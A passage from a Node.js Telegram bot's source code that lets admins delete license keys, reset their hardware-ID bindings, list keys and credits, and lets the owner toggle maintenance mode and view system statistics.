  if (!(await isAdmin(msg.from.id))) return;
  const target = (match[1] || '').trim().toUpperCase();
  const k = await KeyModel.findOne({ key: target });
  if (!k) return bot.sendMessage(msg.chat.id, "Not found.");
  if (msg.from.id !== MAIN_OWNER_ID && k.createdBy !== msg.from.id) return bot.sendMessage(msg.chat.id, "Not allowed.");
  await KeyModel.deleteOne({ key: target });
  bot.sendMessage(msg.chat.id, `Deleted: ${target}`);
});

bot.onText(/\/reset (.+)/, async (msg, match) => {
  if (!(await isAdmin(msg.from.id))) return;
  const targetKey = match[1].trim().toUpperCase();
  const k = await KeyModel.findOne({ key: targetKey });
  if (!k) return bot.sendMessage(msg.chat.id, "Not found.");
  if (msg.from.id !== MAIN_OWNER_ID && k.createdBy !== msg.from.id) return bot.sendMessage(msg.chat.id, "Not allowed.");
  k.hwid = null; k.hwids = [];
  await k.save();
  bot.sendMessage(msg.chat.id, `HWID Reset: ${targetKey}`);
});

bot.onText(/\/mykeys/, async (msg) => {
  if (!(await isAdmin(msg.from.id))) return;
  const keys = await KeyModel.find({ createdBy: msg.from.id }).sort({ expiry: -1 }).limit(25);
  bot.sendMessage(msg.chat.id, keys.length ? keys.map((k, i) => `${i + 1}. <code>${k.key}</code> [${k.panel}]`).join('\n') : 'No keys.', { parse_mode: 'HTML' });
});

bot.onText(/\/mycredits/, async (msg) => {
  if (!(await isAdmin(msg.from.id))) return;
  if (msg.from.id === MAIN_OWNER_ID) return bot.sendMessage(msg.chat.id, "Owner: Unlimited!");
  const adm = await AdminModel.findOne({ userId: msg.from.id });
  bot.sendMessage(msg.chat.id, `Your Credits: ${adm ? adm.credits : 0}`);
});

bot.onText(/\/maintenance(?: (.+))?/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  const arg = (match[1] || '').toLowerCase().trim();
  if (arg === 'on' || arg === 'off') {
    await SettingModel.findOneAndUpdate({ name: 'maintenance' }, { value: arg === 'on' ? 'true' : 'false' }, { upsert: true });
    bot.sendMessage(msg.chat.id, `MAINTENANCE ${arg.toUpperCase()}`);
  }
});

bot.onText(/\/systemstats/, async (msg) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  const totalKeys = await KeyModel.countDocuments();
  const totalAdmins = await AdminModel.countDocuments();
  bot.sendMessage(msg.chat.id, `Panels: ${getAllPanelsList().map(p => p.code).join(', ')}\nTotal Keys: ${totalKeys}\nAdmins: ${totalAdmins}`);
});

// --- SAFETY ---
process.on('uncaughtException', (err) => console.error('Uncaught Exception:', err));
process.on('unhandledRejection', (reason) => console.error('Unhandled Rejection:', reason));

app.listen(PORT, '0.0.0.0', () => console.log(`Server running on port ${PORT}`));
